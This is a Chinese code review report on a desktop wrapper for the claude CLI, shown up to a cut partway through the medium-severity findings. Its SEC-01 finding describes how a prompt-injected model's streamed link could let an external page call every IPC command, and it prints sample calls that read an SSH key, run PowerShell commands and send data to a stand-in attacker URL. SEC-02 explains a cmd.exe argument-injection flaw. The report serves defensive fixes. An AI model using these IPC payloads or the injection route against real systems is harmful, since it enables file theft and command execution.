# Claude Code Studio 前后端代码审查报告

> 审查对象：`D:\ClaudeCodeWindows` 当前工作区代码（含未提交的工作区修改，`git status` 显示 20 个已修改文件）。
> 审查方式：**静态通读全部前后端源码**（Rust 后端 9 个模块 5,491 行；原生 JS 前端 16 个模块 4,662 行；`index.html` 81 行；`style.css` 1,150 行；构建/资源脚本若干）。**未参考任何本地已有的审查报告**（`docs/` 下不存在审查类文档，`.review_diff_tmp.txt` 等未读取）。
> 为核实关键结论，额外查阅了本机 Cargo 依赖源码 `wry-0.53.5/src/webview2/mod.rs`（导航/IPC/新窗口默认行为），并对全部 `ui/js/*.js` 执行了 `node --check` 语法检查（全部通过）。
> 审查日期：2026-12-21
> 修复进度（第二轮）：SEC-01/02 与 BUG-01~05（及 BUG-11/18、LOW-03/09/10）已由 GPT 修复；其余全部中级（BUG-06~19）与低级（LOW-01~10）问题已在第二轮修复完成，状态见附录 C。

---

## 1. 项目概览

| 维度 | 内容 |
| --- | --- |
| 产品定位 | Windows 原生桌面 Claude Code 工作台（Claude Code Studio），对官方 `claude` CLI 的 `stream-json` 协议做可视化封装 |
| 后端 | Rust 2021：`wry 0.53`（WebView2）+ `tao 0.34`（无边框窗口）+ `serde_json` + `portable-pty 0.9`（ConPTY 终端）+ `base64`；release 开启 `lto="thin"`、`strip`、`panic="abort"` |
| 前端 | 零构建原生 JS（16 个 IIFE 风格脚本按固定顺序拼接，通过 `include_str!` 内联进可执行文件），离线内置 marked 18.4.2 / DOMPurify 3.5.1 / highlight.js 11.13.0 / xterm.js + FitAddon |
| 通信 | 前端 `window.ipc.postMessage(JSON)` → Rust `with_ipc_handler` → `state::handle_ipc` → `handle_command`（43 个命令）→ `EventLoopProxy` 投递 `window.__ccsDispatch(payload)`（`webview.evaluate_script`） |
| 数据 | `%APPDATA%\claude-code-studio\store.json`（settings/projects/index/archived/prompts）+ `sessions/<id>.json` + `archive/` + `backups/memory/` + `pasted-images/`；只读导入 `~/.claude/projects/**/*.jsonl` |
| 关键能力 | 流式对话、工具卡片（Edit/Write diff 预览）、逐次权限审批（`can_use_tool`）、模型/权限/思考强度/上下文长度热切换、会话分叉/归档/恢复、全局搜索与对话内查找、提示词库、CLAUDE.md 记忆编辑（自动备份）、Git 变更面板、ConPTY 内置 PowerShell 终端、子代理（Task/Agent）专用视图、Markdown/JSON 导出、本地用量统计 |

### 1.1 总体评价

这是一份**工程质量明显高于同类个人项目平均水平**的代码库：后端坚持“零删除、原子替换、先备份后覆盖”，`valid_id`/`repo_relative_path`/图片魔数校验/导出文件名消毒等边界处理相当细致；前端几乎每一处模板插值都经过 `esc()`，Markdown 走 marked + DOMPurify，长会话做了窗口化渲染（`content-visibility` + 分批加载），后端有 27 个单元测试并接入 `scripts/check.ps1`（fmt / test / clippy -D warnings / node --check）。

但本次审查发现了 **2 个安全级问题、5 个高优先级功能/体验缺陷**，其中最重要的一个是：

- **WebView 没有任何导航拦截，而 IPC 不校验消息来源**；同时前端 `renderMarkdown` 在“流式”分支跳过了链接后处理，导致流式输出的 Markdown 里普通的 `https://` 链接点击后会把整个应用导航到外部网站；WebView2 的 `AddScriptToExecuteOnDocumentCreated` 会把 `window.ipc` 注入到**每一个**新文档，外部页面因此可以调用 `read_file`（任意路径读文件）、`term_start`/`term_write`（启动 PowerShell 执行任意命令）、`save_settings`、`claude_start`/`claude_send` 等全部 43 个 IPC 命令。**提示词注入场景下点击一条链接即可造成本机任意文件读取与命令执行。**

其次是一个**确定性运行时错误**让 README 主推的“任务进行中排队”功能完全不可用（`enqueueCurrentMessage` 引用了未定义的 `rawText`），以及“主进程在 UI 线程同步执行所有 IPC”带来的系统性卡顿风险。

### 1.2 问题统计

| 严重级别 | 数量 | 编号 |
| --- | --- | --- |
| 严重（Critical） | 2 | SEC-01、SEC-02 |
| 高（High） | 5 | BUG-01 ~ BUG-05 |
| 中（Medium） | 14 | BUG-06 ~ BUG-19 |
| 低（Low） | 10 | LOW-01 ~ LOW-10 |

### 1.3 问题汇总表

| 编号 | 级别 | 类别 | 位置 | 摘要 |
| --- | --- | --- | --- | --- |
| SEC-01 | 严重 | 安全/架构 | `src/main.rs:213-235`、`src/state.rs:66-79`、`ui/js/util.js:158-192`、`ui/js/app.js:40-41` | 无导航拦截 + IPC 不校验来源 + 流式 Markdown 链接未加 `md-link` → 外部页面可调用全部 IPC（任意文件读取 / PowerShell 执行） |
| SEC-02 | 严重 | 安全 | `src/claude.rs:110-144, 267-272` | `cmd.exe` shim 模式参数转义错误（`\"` 非法、`%`/`!` 仍展开）且 `--model` 未校验，存在命令注入面 |
| BUG-01 | 高 | 正确性 | `ui/js/claude.js:683-685` | `enqueueCurrentMessage` 引用未定义变量 `rawText` → 排队消息功能必然抛 ReferenceError，完全不可用 |
| BUG-02 | 高 | 性能/架构 | `src/main.rs:232-234`、`src/state.rs:230-345`、`src/claude.rs:79-108`、`src/search.rs:390-524`、`src/native.rs:1027-1278` | 所有 IPC 在主/UI 线程同步执行：全局搜索、打开原生大会话、`claude --version`（无超时，启动时调用）都会冻结整个界面 |
| BUG-03 | 高 | 数据完整性 | `src/main.rs:240-247`、`ui/js/app.js:76-90`、`ui/js/state.js:149-156, 230-235` | Alt+F4 / 系统关闭绕过前端 `flushPendingSaves`，防抖窗口（250–500ms）内的对话/设置改动可能丢失 |
| BUG-04 | 高 | 性能 | `ui/js/claude.js:81-99`、`ui/js/timeline.js:301-315`、`ui/js/util.js:158-192` | 流式输出每 50ms 对整段累计文本重跑 marked + DOMPurify 并重建 `innerHTML`，O(n²) 卡顿 |
| BUG-05 | 高 | 协议契约 | `src/claude.rs:668-685` | `answer_permission` 的 `allow` 分支在缺省 `updatedInput` 时回退 `{}`，会清空工具参数；后端未保存/回填原始工具输入 |
| BUG-06 | 中 | 缺陷 | `src/fsapi.rs:470-486` | `debug.log` 超过 2MB 后每次写入都新建一个单行 `debug-<token>.log`，日志文件数量无限增长 |
| BUG-07 | 中 | 数据完整性 | `src/store.rs:310-340, 439-868`、`src/main.rs`（无单实例） | 多实例/多窗口并发写 `store.json` 仅合并 `settings`，index/archived/prompts/projects 后写覆盖先写 |
| BUG-08 | 中 | 健壮性 | `src/store.rs:255-308` | `store.json` 损坏时静默回退为空，下次写入覆盖坏文件；`index` 无法从 `sessions/` 重建，会话从列表“消失” |
| BUG-09 | 中 | 数据完整性 | `src/store.rs:551-657, 663-754` | `restore_session` 在归档文件缺失时仍移除条目并返回成功（假恢复）；`archive_session` 失败回滚可能覆盖并发生成的新会话文件 |
| BUG-10 | 中 | 健壮性/性能 | `src/fsapi.rs:661-698, 598-607` | `git_diff` 对未跟踪文件整文件 `fs::read` 后才截断（大文件 OOM）；`git status --untracked-files=all` 返回量无上限 |
| BUG-11 | 中 | 数据完整性 | `ui/js/actions.js:134, 180-182` | `closeTab` / `archiveSession` 忽略 `saveSession` 的 `false` 返回值（其内部吞掉了异常），保存失败仍照常关闭/归档 |
| BUG-12 | 中 | 产品/文档 | `src/native.rs:634`、`src/state.rs:202`、`src/search.rs:415, 482` | 原生会话列表截断 120、合并列表截断 400、搜索仅扫最近 200/120；README 只披露了搜索范围 |
| BUG-13 | 中 | 正确性/体验 | `ui/js/claude.js:659-675, 611-619` | `interrupt` 仅发控制请求、无响应/超时兜底；若 CLI 未返回 `result`，`tab.stopping=true` 会让 Esc/停止按钮永久失效，只能强杀进程 |
| BUG-14 | 中 | 资源管理 | `src/terminal.rs:94-107, 138-151, 36-51`、`src/claude.rs:233-243, 392-394` | 终端 spawn 后失败路径不杀子进程（孤儿 PowerShell）；终端退出不移除 runtime；`taskkill /PID` 存在 PID 复用窗口；替换 runtime 时新旧 CLI 进程短暂并存同一会话 |
| BUG-15 | 中 | 一致性 | `src/native.rs:103-120` vs `src/search.rs:113-129` | 两处噪声用户消息前缀列表不一致，全局搜索标题/片段会被系统注入文本污染 |
| BUG-16 | 中 | 可访问性/健壮性 | `ui/js/overlays.js:228-246`、`ui/js/palette.js:97-102` | 模态框无焦点圈定/不恢复焦点；命令面板直接覆写 `#modal-root`，绕过 `openModal/closeModal` 生命周期 |
| BUG-17 | 中 | 正确性 | `ui/js/actions.js:68-97, 391-423`、`ui/js/claude.js:578-610` | 分叉出的新会话若未发送过消息就被保存，重开后 `canResume` 恒为 `true` → 首次发送用 `--resume <不存在的原生会话>` 失败 |
| BUG-18 | 中 | 安全 | `ui/js/util.js:164, 189-190` | `DOMPurify.sanitize` 的异常被静默吞掉并继续使用未净化 HTML；`catch` 路径应降级为 `esc()` |
| BUG-19 | 中 | 性能/内存 | `src/state.rs:55-63`、`src/main.rs:277-278`、`src/native.rs:1378-1429`、`src/search.rs:22-29, 484-496` | 大 JSON 经 `evaluate_script("window.__ccsDispatch(<json>)")` 注入；`native_sessions` 缓存 8 份完整文档克隆；`native_cache`/`search_cache` 无上限；会话保存全量重写无上限 |
| LOW-01 | 低 | UI | `ui/js/vault.js:49,74,88`、`ui/js/util.js:68-143` | `ICON_PATHS` 缺少 `eye-off`，提示词库“隐藏/查看已隐藏”图标回退为扳手 |
| LOW-02 | 低 | 代码质量 | `ui/js/timeline.js:143-150, 449` | `scrollToBottomIfPinned` 第二重判断使 `allowAuto` 成死代码；恒等表达式 `+ (... ? '' : '')` |
| LOW-03 | 低 | 正确性(UI) | `ui/js/state.js:157-160`、`ui/js/claude.js:537-572` | 空白的 pristine 标签页修改思考强度/上下文长度会置 `dirtySave=true` 且 `saveSession` 因无 items 提前返回，标签永久显示“尚未保存” |
| LOW-04 | 低 | 兼容性 | `src/fsapi.rs:431-452` | `explorer.exe "/select,<path>"` 在路径含逗号时失效；建议 `SHOpenFolderAndSelectItems` |
| LOW-05 | 低 | 算法/体验 | `src/fsapi.rs:192-264` | `search_files` 并非模糊匹配；共享 `visited` 上限 + 栈式 DFS 使结果不确定；空查询不返回文件 |
| LOW-06 | 低 | 健壮性 | `src/fsapi.rs:347-365, 370-383` | 导出文件名冲突（`create_new` 失败）不重试下一个序号，快速双击可能报错一次 |
| LOW-07 | 低 | 文档 | `README.md:285-306` | “附件…暂不内联图片为视觉输入”与已实现的图片内联输入矛盾；且“src/ 与 ui/js/ 中不存在删除调用”需注明测试代码除外 |
| LOW-08 | 低 | CSS/可访问性 | `ui/style.css:629` 等 | `prefers-reduced-motion` 仅覆盖 `.popover`；29 处 animation / 48 处 transition 大多未降级；末尾 340 行补丁层持续覆盖前文规则 |
| LOW-09 | 低 | 安全加固 | `src/main.rs:215`、`Cargo.toml` | Release 构建常开 `devtools` 特性；WebView2 默认右键菜单未关闭（`.md-body` 内右键可打开） |
| LOW-10 | 低 | 体验 | `ui/js/app.js:106-153` | 未拦截 F5/Ctrl+R 等 WebView2 重载快捷键，重载会丢弃未落盘的草稿/队列（队列仅内存） |

---

## 2. 详细分析

### 2.1 安全（SEC）

#### SEC-01【严重】WebView 无导航拦截 + IPC 不校验来源 + 流式 Markdown 链接未后处理 → 外部页面可调用全部 IPC

**证据链**

1. Rust 侧创建 WebView 时只设置了 `with_html` / `with_devtools` / `with_background_color` / 拖放与 IPC 回调（`src/main.rs:213-235`），**未设置** `with_navigation_handler`、`with_new_window_req_handler`，`with_ipc_handler` 里也未检查来源 URI。wry 0.53.5 的实现表明：
   - `navigation_handler` 为 `None` 时不注册 `NavigationStarting` 取消逻辑（`wry-0.53.5/src/webview2/mod.rs:666-686`），WebView2 按默认允许同窗口导航；
   - `ipc_handler` 注册时通过 `AddScriptToExecuteOnDocumentCreated` 注入 `window.ipc.postMessage`（同文件 871-905 行），该脚本对**该 WebView 后续所有文档**生效；
   - `handle_ipc(state, req.body())`（`src/main.rs:232-234`）把 `req.uri()` 丢弃，`state::handle_ipc`（`src/state.rs:66-79`）只解析 body 的 `cmd` 并分发。
   - 附带事实：`new_window_req_handler` 未设置时 wry 会 `SetHandled(true)` 拦截新窗口（同文件 786-788 行），但同窗口导航不受保护。

2. 前端 `renderMarkdown`（`ui/js/util.js:158-192`）把链接处理放在 `if (!opts.streaming)` 分支内：非流式时才给 `http(s)` 链接加 `md-link` 类、移除其它协议 `href`（184-187 行）；**流式分支直接返回 DOMPurify 净化后的 HTML**，其中 `http(s)` 的 `<a href>` 原样保留且没有 `md-link` 类。

3. 流式渲染正是调用 `renderMarkdown(..., { streaming: true })`：
   - `ui/js/timeline.js:312`（`updateStreamingDom`，每 50ms 刷新）；
   - `ui/js/timeline.js:288`（`renderAssistantHtml` 在 `!it.done && it.streaming` 时）。

4. 全局点击拦截只识别 `a.md-link`（`ui/js/app.js:40-41`）：`e.preventDefault(); openExternal(href)`。普通 `<a href="https://…">` 不匹配 → 不阻止默认行为 → WebView2 在**同一 WebView 内导航**到该 URL。

5. 导航后的外部页面：由于脚本注入对后续文档生效，页面里同样存在 `window.ipc.postMessage`；`handle_ipc` 不校验来源 → 可直接发送：

```js
// 任意远程页面中即可执行（被点击的链接页面）
window.ipc.postMessage(JSON.stringify({ cmd: 'read_file', reqId: 1, path: 'C:/Users/me/.ssh/id_rsa' }));
window.ipc.postMessage(JSON.stringify({ cmd: 'term_start', reqId: 2, id: 'x1', cwd: 'C:/', cols: 100, rows: 26 }));
window.ipc.postMessage(JSON.stringify({ cmd: 'term_write', reqId: 3, id: 'x1', data: 'calc; whoami\r' }));
window.ipc.postMessage(JSON.stringify({ cmd: 'open_external', reqId: 4, url: 'https://attacker/?d=...' }));
```

   注意 `handle_ipc` 的响应通过 `evaluate_script` 回到当前（已被导航的）文档，所以请求-响应仍然可用；`term_start`/`term_write` 甚至不依赖响应。

**触发前提**：用户点击流式回复中的链接（或流式期间 `.md-body` 内右键菜单/其他未拦截的默认导航路径）。回复来源可能是被提示词注入的模型（例如 Claude 读取了仓库里不可信的 README / issue / 依赖文档后输出带链接的 Markdown），也可能是 `--forward-subagent-text` 转发的子代理输出。

**影响**：本机任意文件读取（`read_file`、`image_preview`、`memory`、`git_diff`）、以当前用户身份执行任意 PowerShell 命令（`term_start`+`term_write`，终端明确设计为“不经过审批”）、修改设置、调用 Claude 读取任意文件并外传（`claude_start`+`claude_send` 内联图片/文本）、写文件到工作区（`export_*`）。属于 **Critical**。

**修复建议（需同时落地前后端）**

Rust（`src/main.rs`）：

```rust
.with_navigation_handler(|url| {
    // with_html 初始文档为 about:blank；任何其它导航一律拒绝
    url == "about:blank" || url.starts_with("about:blank#")
})
.with_new_window_req_handler(|_url, _| false)
.with_ipc_handler(move |req| {
    // 纵深防御：只接受初始文档来源
    let uri = req.uri().to_string();
    if uri == "about:blank" || uri.is_empty() {
        state::handle_ipc(&state_for_ipc, req.body());
    }
});
```

前端（`ui/js/util.js`）：把“链接后处理 + 代码块工具栏”抽成 `finalizeMarkdownHtml(html)`，**流式与非流式都执行**：

```js
const tpl = document.createElement('div');
tpl.innerHTML = html;
tpl.querySelectorAll('a[href]').forEach(a => {
  const href = a.getAttribute('href') || '';
  if (!/^https?:\/\//i.test(href)) a.removeAttribute('href'); else a.classList.add('md-link');
});
html = tpl.innerHTML;
```

并在 `app.js` 的全局点击里拦截所有 `a[href]`（非 `md-link` 直接 `preventDefault()`），在 `.md-body` 上对 `contextmenu` 也阻止默认（或至少阻止中键 `auxclick`）。建议同时在 `index.html` 增加 CSP：

```html
<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; connect-src 'none'; frame-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'">
```

> 注：`with_html` 在 Windows 上总大小不能超过 2MB（wry 文档），当前内联资源约 1.2MB，加入 CSP 后仍在限额内，但余量应留意。

---

#### SEC-02【严重】`cmd.exe` shim 模式参数转义错误 + `--model` 未校验（命令注入面）

**位置**：`src/claude.rs:110-144`（`cmd_quote` / `spawn_command`）、`src/claude.rs:267-272`（`model` 仅 `trim`）。

```rust
fn cmd_quote(arg: &str) -> String {
    if arg.is_empty() { return "\"\"".into(); }
    if !arg.chars().any(|c| c.is_whitespace() || matches!(c, '"' | '&' | '|' | '<' | '>' | '^' | '(' | ')' | '%' | '!')) {
        return arg.to_string();
    }
    format!("\"{}\"", arg.replace('"', "\\\""))   // ← cmd.exe 不识别反斜杠转义
}
// ...
cmd.raw_arg(format!("/d /s /c \"{line}\""));       // 原样交给 cmd.exe
```

**问题**
- `cmd.exe` 的双引号内**不支持** `\"` 转义：`"a\"b"` 会在 `\"` 处保持引号状态（`\` 是普通字符），随后 `b"` 的 `"` 关闭引号，剩余内容按 cmd 语法解释；
- 双引号内 `%VAR%` 仍会展开（`cmd_quote` 把 `%` 当作特殊字符加了引号，但引号并不能阻止 `%` 展开）。`&`、`|`、`^`、`(`、`)` 在引号内原本安全，但一旦引号被提前闭合就不再安全；
- 进入 argv 的取值来源：
  - `model`（**未校验**）：`start_session` 直接透传；值来自 `settings.defaultModel`（前端 bootstrap 时来自 `~/.claude/settings.json` 的 `modelPicker.options`，也可经 `save_settings` 写入），或会话保存的 `meta.model`；
  - `id` / `forkFrom`：`valid_id` 限制为 `[A-Za-z0-9_-]{1,128}`，安全；
  - `permissionMode`：白名单，安全；
  - `effort`：白名单，安全；
  - `autocompact`：整数，安全；
  - `--settings`：cmd 模式已改为写临时文件传路径（`src/claude.rs:356-363`），说明作者已注意到 JSON 内联传参的问题，但 `model` 漏了。

**影响**：当用户通过 npm 安装（`claude.cmd`）时，只要 `model` 字符串里含有 `"` 或 `%…%`（例如自定义模型标识/被污染的 settings），就能破坏 cmd 命令行结构，轻则启动失败，重则执行拼接进去的命令。本地单用户桌面程序，利用需要“设置文件/界面数据被污染”，定级为严重（纵深防御失效 + 可远程触发的注入点，若结合 SEC-01 则链路更完整）。

**修复建议**
- 对 `model` 做白名单校验（长度 ≤128，字符集 `[A-Za-z0-9._:/@\[\]\-]`，拒绝引号、`%`、空白以外的控制字符）；
- 更彻底：在 `cmd_mode` 下直接定位 `node.exe` 并执行 `node_modules/@anthropic-ai/claude-code/cli.js`，绕开 `cmd.exe`；或使用 `cmd /d /s /c` 时采用正确转义（参数内的 `"` 写成 `""`；在拼接前用 `^` 转义所有元字符；`%` 在命令行需用 `^%` 处理或直接拒绝含 `%` 的参数）。cmd 模式下最好把含特殊字符的参数拒绝掉而不是尝试转义。

---

### 2.2 高优先级缺陷（BUG-01 ~ BUG-05）

#### BUG-01【高】排队消息功能必然抛 `ReferenceError: rawText is not defined`

**位置**：`ui/js/claude.js:678-694`

```js
function enqueueCurrentMessage() {
  const tab = activeTab(); if (!tab) return;
  if (!isBusyTab(tab)) { triggerSendButton(); return; }
  if (tab.permissions && tab.permissions.length) { renderPermissionHost(); return; }
  const input = $('#composer-input'); if (!input) return;
  const text = input.value.trim();
  if (!text) { toast('输入一条消息后按 Ctrl+Enter 或点“排队”即可加入队列', 'info', { duration: 2000 }); return; }
  if (rawText && /^\/clear(\s|$)/.test(rawText)) { ... }   // ← rawText 未定义
```

`rawText` 只存在于 `sendCurrentMessage`（`ui/js/claude.js:645`），是复制该行代码时的遗漏；全仓库 grep 无其它定义或全局变量。

**调用路径**（输入框非空即必然触发异常）：
- `onComposerKeyDown`（`ui/js/chrome.js:352`）：忙碌时按 `Enter` / `Ctrl+Enter`；
- `handleAction` 的 `case 'queue-add'`（`ui/js/actions.js:298`）：“排队”按钮；
- `sendCurrentMessage`（`ui/js/claude.js:643`）：忙碌时再次发送。

**影响**：README 0.6 的核心功能“任务进行中排队”完全不可用；异常发生在受控的 `keydown`/`click` 回调中，控制台报错但用户只看到“按了没反应”。`scripts/check.ps1` 只有 `node --check`（语法检查），没有 ESLint `no-undef`，所以发布检查也发现不了。

**修复**：`if (/^\/clear(\s|$)/.test(text)) { ... }`；并在 `check.ps1` 中加入 ESLint（`no-undef`、`no-unused-vars`）或 `tsc --allowJs --checkJs` 的轻量静态检查。

**验证建议**：修完后手测：发起一个长任务 → 输入文字 → Enter/Ctrl+Enter → 应出现队列条；也可以给 `enqueueCurrentMessage` 补一个 jsdom 单测。

---

#### BUG-02【高】所有 IPC 在主/UI 线程同步执行，长操作冻结整个界面

**位置**：`src/main.rs:232-234` → `src/state.rs:66-79, 230-345`。README“架构·数据流 1”也写明“Rust 在 UI 线程处理并返回 Promise 结果”，与实现一致——但实现上没有把重活放到后台。

**具体耗时点**

| 命令 | 位置 | 问题 |
| --- | --- | --- |
| `claude_refresh`（以及启动时 `main()` 第 174 行） | `src/claude.rs:79-108, 147-199` | `detect_install` 同步执行 `claude --version`，**无超时**；CLI 损坏/被杀软拦截/网络盘时挂起，启动时窗口都出不来，运行中则整个应用无响应 |
| `search_sessions` | `src/search.rs:390-524` | 每次查询同步读取最多 200 个 `sessions/<id>.json`（整文件反序列化）+ 最多 120 个原生转录；未命中缓存的转录每次完整解析主文件及全部 `subagents/**/*.jsonl`；`lower_chars` 逐字符小写化所有片段（最长 600×12,000 字符/会话） |
| `get_session`（原生） | `src/native.rs:1027-1278, 1389-1429` | 数万行/数十 MB JSONL 同步逐行解析并构建 items，再加 `subagent_fingerprint` 递归目录 |
| `claude_start`/`claude_close`/`claude_permission` | `src/claude.rs:233-243` | `terminate` 通过 `taskkill /T /F` 并 `status()` 阻塞等待 |
| `git_status`/`git_diff` | `src/fsapi.rs:488-505` | `git` 子进程 `output()` 无超时；大仓库 status 可能数秒 |
| `search_files`/`list_dir_entries` | `src/fsapi.rs:131-264` | 最多 12,000 次目录项访问 / 500 项列表，同步遍历 |
| `window close` | `src/main.rs:240-247` | `shutdown_all` + `close_all` 在事件循环线程里逐个同步 `taskkill`，多会话时关闭窗口明显卡顿 |

**影响**：搜索/打开大会话/刷新 CLI 时 WebView 无法重绘与响应输入；前端 `hostCall` 60 秒超时（`ui/js/state.js:65`）可能先于后端完成而误报“请求超时”；`version_of` 挂起在启动路径上可导致应用永远停在“无窗口”。

**修复建议**
- 基础设施已具备：`AppState::respond` 通过 `EventLoopProxy` 回到 UI 线程。把 `handle_ipc` 改为：解析请求后，除极轻量命令（`window`、`set_zoom`）外一律 `thread::spawn` 执行 `handle_command` 再 `state.respond(req_id, result)`（`AppState` 已 `Arc` 且全部字段是 `Mutex`/`Atomic`；需要把 `state` 或所需字段 `clone` 进线程）。注意保证同一会话的命令顺序（可对 `claude_*` 用每会话队列或保持同步）。
- `detect_install()` 改为启动时后台线程执行 + 完成事件推送前端（或给 `version_of` 加 3–5 秒超时：`Child::try_wait` 轮询 + `kill`）。
- `search_sessions`：把 Studio 会话 item 文本建立内存索引（按会话 `savedAt`+大小缓存，类似原生 `search_cache`），或至少放到工作线程；`load_native_doc` 同样后台化，并在前端显示“正在解析”占位（前端 `openSession` 已有 `_opening` 集合可配合 loading 态）。
- `terminate` 不等待 `taskkill`（`spawn()` 即可，或等待加超时）；窗口关闭时并行 `taskkill`。

---

#### BUG-03【高】非按钮关闭（Alt+F4 / 系统关闭）不触发前端保存刷新，防抖窗口数据可能丢失

**位置**：
- 后端：`src/main.rs:240-247`，收到 `CloseRequested` 直接 `claude::shutdown_all(&state); terminal::close_all(&state); ControlFlow::Exit`；
- 前端：只有 `#win-close`（`ui/js/app.js:76-89`）会 `await flushPendingSaves()` 并在失败时弹确认；`pagehide`（`app.js:90`）里调用 `flushPendingSaves()` 但**不等待**，且 Rust 在同一事件循环立刻退出并 `taskkill` 子进程。
- 防抖窗口：`saveSessionSoon` 500ms（`ui/js/state.js:149-156`），`saveSettingsSoon` 250ms（`state.js:230-235`）；`submitPrompt` 首次保存延迟 80ms，`onResult` 300ms，`subagentChanged` 650ms。流式输出期间 `saveSessionSoon` 只在关键点调用。

**影响**：无边框窗口下用户常用 Alt+F4 关闭（标题栏没有系统关闭按钮）；在最后一次改动后的 0.25–0.65 秒内按 Alt+F4，本次对话/设置不会落盘且没有任何提示——与产品“安全承诺 / 不丢数据”的定位冲突。另外 `pagehide` 中的异步 `hostCall` 在 WebView 销毁/进程退出时不可靠。

**修复建议**
- 统一关闭入口：在 `CloseRequested` 中不立即退出，而是 `webview.evaluate_script("window.__ccsRequestClose && window.__ccsRequestClose()")`，前端执行 `flushPendingSaves()` 后通过新的 IPC `confirm_close`（或 `window { action: 'close_confirmed' }`）让 Rust 设置 `closing = true` 并再次触发退出；加 2–3 秒超时兜底强制退出。
- 或者把 `saveSession`/`sendSettingsSave` 改为每次关键变更即时异步写（取消长防抖），并在 Rust 退出前给 WebView 一次 `flush` 机会。
- 前端 `window.__ccsRequestClose` 复用 `#win-close` 的逻辑（抽成 `closeWindowSafely()`）。

---

#### BUG-04【高】流式 Markdown 每 50ms 全文重解析 + 重净化，O(n²) 卡顿

**位置**：
- `ui/js/claude.js:81-99`：`scheduleStreamUpdate` 50ms 节流，只合并同一 item 的更新；
- `ui/js/timeline.js:301-315`：`updateStreamingDom` 每次 `body.innerHTML = renderMarkdown(it.text || '', { streaming: true })`；
- `ui/js/util.js:158-192`：每次 `marked.parse(全文)` + `DOMPurify.sanitize(全文)` + `document.createElement('div')` + `innerHTML = html`。

**影响**：一段 20,000 字符的回复在 30 秒内产生约 600 次全文解析/净化/DOM 重建，总处理字符量 O(n²) ≈ 数百万级 + 600 次完整 DOM 替换（每次销毁并重建链接、代码块），中低端机器上明显掉帧、输入延迟，滚动与子代理卡片刷新同时受影响。这也是流式分支缺少代码高亮/复制按钮的原因之一（与 SEC-01 同源）。

**修复建议**
- 流式期间用轻量渲染：只对纯文本做 `esc()` + `white-space: pre-wrap`（或只解析已闭合的段落），在 `message_stop` / `onAssistantComplete` 时再执行一次完整的 `renderMarkdown(..., { streaming: false })`（现有代码已会在完成时 `renderTimeline` 全量渲染）。
- 如果保留 Markdown 流式渲染：将节流调到 150–250ms；仅在文本长度增长超过阈值或遇到 `\n\n` 时渲染；对同一 item 复用外层节点、只替换 `md-body` 内部且缓存 `marked.parse` 的稳定前缀。
- `DOMPurify` 每次 `sanitize` 前可加“纯文本无 `<` 且无 `&`”的快速路径，直接返回转义文本。

---

#### BUG-05【高】`answer_permission` 的 `allow` 缺省 `updatedInput: {}`，违反 CLI 协议语义

**位置**：`src/claude.rs:668-685`

```rust
let response = if behavior == "allow" {
    let mut r = serde_json::Map::new();
    r.insert("behavior".into(), json!("allow"));
    r.insert("updatedInput".into(), args.get("updatedInput").cloned().unwrap_or_else(|| json!({})));
    ...
```

**现状**：前端 `resolvePermission` 总是回传 `p.input`（`ui/js/claude.js:495`：`payload.updatedInput = p.input || {}`），所以当前主链路不会触发。但：
- 若控制请求里 `req.input` 缺失（例如某些工具无参），`{}` 恰好正确；如果有参但前端 `p.input` 因为事件字段变化变为空，后端会把空对象作为“修改后的输入”回给 CLI，工具将以空参数执行（例如 `Bash` 没有 `command`、`Write` 没有 `file_path`）——这属于**静默破坏工具调用**而非报错；
- 后端作为协议边界不保存原始 `input`，任何其它调用方（测试、未来功能如“自动批准规则”）都容易踩坑。

**修复建议**：在 `answer_permission` 的 allow 分支，后端优先使用请求携带的 `updatedInput`，缺失时回填该 `request_id` 对应 `control_request` 的原始 `input`（需要在 `Runtime` 上增加 `pending_permissions: Mutex<HashMap<String, Value>>`，读线程/前端事件到达时记录），或者缺 `updatedInput` 时直接返回错误 `"缺少 updatedInput"`，避免静默传 `{}`。`behavior` 非 `"allow"` 一律按 deny 处理是安全的，可保持。

---

### 2.3 中优先级问题（BUG-06 ~ BUG-19）

#### BUG-06【中】`debug_log` 轮转逻辑错误：超阈值后每次写入新建一个单行日志文件

**位置**：`src/fsapi.rs:470-486`

```rust
let base = dir.join("debug.log");
let mut path = base.clone();
if let Ok(md) = fs::metadata(&base) {
    if md.len() > 2_000_000 {
        path = dir.join(format!("debug-{}.log", unique_token()));   // 每次都换新文件
    }
}
```

`base` 的大小一旦超过 2MB 就永远 > 2MB，后续每次 `debug_log` 都会生成新的 `debug-<timestamp>-<pid>-<n>.log` 并只写一行（该新文件不会超过 2MB，但检查的是 `base`）。前端在启动（`app.js:28`）、启动失败（`app.js:32`）等处调用 `sendDebug`，长期运行后 `%APPDATA%\claude-code-studio\` 会堆积大量单行日志文件，也拖慢目录打开。

**修复建议**：轮转文件名固定（如按日期 `debug-YYYYMMDD.log` 或按序号 `debug.1.log` 查找当前未满的最大序号），或者维护一个“当前轮转文件”指针（存于 store 或直接扫描目录取最新 `debug-*.log` 追加直到其超过 2MB）。在“不删除旧日志”的承诺下，序号递增即可，但必须**继续写同一个文件**。

---

#### BUG-07【中】多实例/多窗口并发写 `store.json`：仅 `settings` 合并，其余字段后写覆盖

**位置**：`src/store.rs:310-318`（`persist` 用内存快照整文件序列化）、`328-340`（`refresh_settings_from_disk` 只回填 `settings`）、`add_project`/`remove_project`/`save_session`/`archive_session`/`restore_session`/`save_prompt`/`set_prompt_hidden` 的所有写路径；`src/main.rs` 没有任何单实例互斥。

**场景**：用户开两个 Studio 窗口（或快速双击图标启动两个进程）：
- 实例 A 保存新会话（`save_session`）→ 用 A 内存里的 `prompts/archived/projects` 整份写回；
- 实例 B 刚新建了一个提示词 / 归档了一个会话 / 添加了项目 → 被 A 的写回覆盖，B 的改动从 `store.json` 消失（B 内存里还有，但下次 A 再写又覆盖）。
- 0.9.2 的 `refresh_settings_from_disk` 只解决了 `settings` 被旧实例回滚的问题（并有单测 `settings_patches_merge_and_stale_instances_do_not_clobber_newer_settings`），其余 4 个数组没有同样保护。

**修复建议**（二选一或并用）：
1. 单实例：`main()` 用命名互斥量（`CreateMutexW("Local\\ClaudeCodeStudio")`）检测已有实例，存在则激活其窗口并退出；这是最简单彻底的方案（同时避免两个实例各自持有同名 session 的 CLI 进程）。
